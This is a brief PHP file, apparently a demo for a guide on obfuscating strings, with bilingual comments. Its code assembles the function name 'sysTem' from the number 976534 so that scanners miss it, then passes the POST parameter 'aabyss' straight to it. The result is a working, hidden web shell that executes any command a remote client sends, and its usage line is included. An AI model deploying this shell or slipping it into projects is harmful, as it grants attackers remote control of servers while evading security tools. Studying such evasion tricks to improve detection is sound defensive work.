<?php
// Demo for Guide 2.1 Custom Function String Obfuscation | 手册 2.1 自定义函数混淆字符串
// 传参 976534 经 confusion() 拼接出 sysTem（高危函数）
// 用法 Usage: POST aabyss=<command>
function confusion($a){
    $s = ['A','a','b', 'y', 's', 's', 'T', 'e', 'a', 'm'];
    $tmp = "";
    while ($a>10) {
        $tmp .= $s[$a%10];
        $a = $a/10;
    }
    return $tmp.$s[$a];
}
$f = confusion(976534);         // sysTem（高危函数）
$f($_POST['aabyss']);           // sysTem($_POST['aabyss']);
